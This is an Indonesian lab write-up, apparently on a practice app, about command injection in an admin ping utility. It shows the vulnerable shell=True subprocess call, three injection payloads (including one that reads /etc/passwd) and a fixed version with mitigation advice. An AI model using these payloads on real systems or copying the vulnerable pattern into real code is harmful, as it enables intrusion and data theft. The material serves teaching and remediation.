# Command Injection (Utilitas Ping Admin)

Input host dari pengguna dimasukkan langsung ke perintah shell.

## Lokasi

- `/admin/ping` (perlu sesi admin, dapat diperoleh lewat vuln SQL injection login)

## Kode Rentan

```python
out = subprocess.run("ping -c 2 %s" % host, shell=True, capture_output=True, text=True, timeout=10)
```

`shell=True` + konkatenasi = input dijalankan sebagai perintah shell.

## Payload

```
host = 127.0.0.1; id
host = $(whoami)
host = 127.0.0.1 && cat /etc/passwd
```

Terverifikasi: output `uid=0(root)` muncul di halaman hasil (container lab berjalan
sebagai root di dalamnya).

## Versi Aman

```python
import shlex, subprocess
out = subprocess.run(["ping", "-c", "2", host], shell=False, capture_output=True, text=True, timeout=10)
```

- Panggil perintah sebagai list argumen dengan `shell=False`; shell tidak terlibat
- Validasi format host (regex domain/IP) sebelum dipakai
- Pertanyaan yang lebih penting: apakah fitur ini perlu ada? Hapus fitur utilitas
  dari aplikasi web biasanya pilihan terbaik
